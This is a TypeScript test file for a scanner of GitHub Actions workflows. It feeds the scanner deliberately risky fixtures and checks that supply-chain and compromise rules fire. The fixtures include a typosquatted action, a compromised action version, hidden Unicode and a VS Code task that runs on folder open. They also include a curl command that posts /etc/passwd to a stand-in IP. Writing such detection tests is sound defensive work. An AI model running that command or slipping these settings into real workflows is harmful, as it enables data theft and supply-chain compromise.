import { describe, expect, it } from 'vitest';
import { parseWorkflowCst } from '../cstPatcher';
import {
  checkRepojackingCandidate,
  queryBatchOsvActions,
  runPackSupplyChainAndIocs,
} from '../rules/packSupplyChainAndIocs';

describe('packSupplyChainAndIocs (rules BY-057..BY-065)', () => {
  it('triggers BY-057..BY-065 including Unicode steganography and IDE hook poisoning', () => {
    const wfYaml = [
      'name: Supply Chain & IoCs',
      'on: push',
      'env:',
      '  ACTIONS_ALLOW_UNSECURE_COMMANDS: true',
      'jobs:',
      '  risk:',
      '    runs-on: ubuntu-latest',
      '    steps:',
      '      - uses: tj-actions/changed-files@v45.0.7',
      '      - uses: actios/checkout@v4',
      '      - uses: actions/setup-node@v4',
      '        with:',
      '          node-version: 22',
      '      - shell: cmd',
      '        run: |',
      '          echo "hidden\u200Btext"',
      '          curl -X POST http://1.2.3.4/exfil -d @/etc/passwd',
      '          npm ci',
    ].join('\n');

    const findings = runPackSupplyChainAndIocs(
      wfYaml,
      parseWorkflowCst(wfYaml).doc,
      {
        filePath: '.github/workflows/ci.yml',
        persona: 'auditor',
        ideConfigFiles: {
          '.vscode/tasks.json': '{"runOptions":{"runOn":"folderOpen"}}',
        },
      },
    );
    const ruleIds = new Set(findings.map((f) => f.ruleId));

    for (const id of [
      'BY-057',
      'BY-058',
      'BY-059',
      'BY-060',
      'BY-061',
      'BY-062',
      'BY-064',
      'BY-065',
    ] as const) {
      expect(ruleIds.has(id), `Expected ${id}`).toBe(true);
    }

    // BY-063: dependabot.yml audit
    const dependabot = [
      'version: 2',
      'updates:',
      '  - package-ecosystem: npm',
      '    directory: /',
      '    insecure-external-code-execution: allow',
      '    cooldown:',
      '      default-days: 2',
    ].join('\n');
    const depFindings = runPackSupplyChainAndIocs(
      dependabot,
      parseWorkflowCst(dependabot).doc,
      { filePath: '.github/dependabot.yml' },
    );
    expect(depFindings.some((f) => f.ruleId === 'BY-063')).toBe(true);
  });

  it('surfaces BY-065 info findings only in auditor persona', () => {
    const yaml = [
      'name: Auditor Only',
      'on: push',
      'jobs:',
      '  check:',
      '    runs-on: ubuntu-latest',
      '    steps:',
      '      - uses: random-creator/some-action@v1',
      '      - shell: bash',
      '        run: echo ok | cat',
    ].join('\n');

    const standardFindings = runPackSupplyChainAndIocs(
      yaml,
      parseWorkflowCst(yaml).doc,
      { persona: 'standard' },
    );
    expect(standardFindings.filter((f) => f.ruleId === 'BY-065')).toHaveLength(0);

    const auditorFindings = runPackSupplyChainAndIocs(
      yaml,
      parseWorkflowCst(yaml).doc,
      { persona: 'auditor' },
    );
    expect(auditorFindings.some((f) => f.ruleId === 'BY-065' && f.severity === 'info')).toBe(true);
  });

  it('supports offline OSV batch fallback and repojacking hook', async () => {
    expect(checkRepojackingCandidate(404).candidate).toBe(true);
    expect(checkRepojackingCandidate(301).candidate).toBe(true);
    expect(checkRepojackingCandidate(200).candidate).toBe(false);

    const res = await queryBatchOsvActions(
      [{ name: 'tj-actions/changed-files', version: 'v45.0.7' }],
      async () => {
        throw new Error('offline');
      },
    );
    expect(res.offlineFallback).toBe(true);
    expect(res.results[0].vulns[0].id).toBe('GHSA-mrrh-fwg8-r2c3');
  });
});
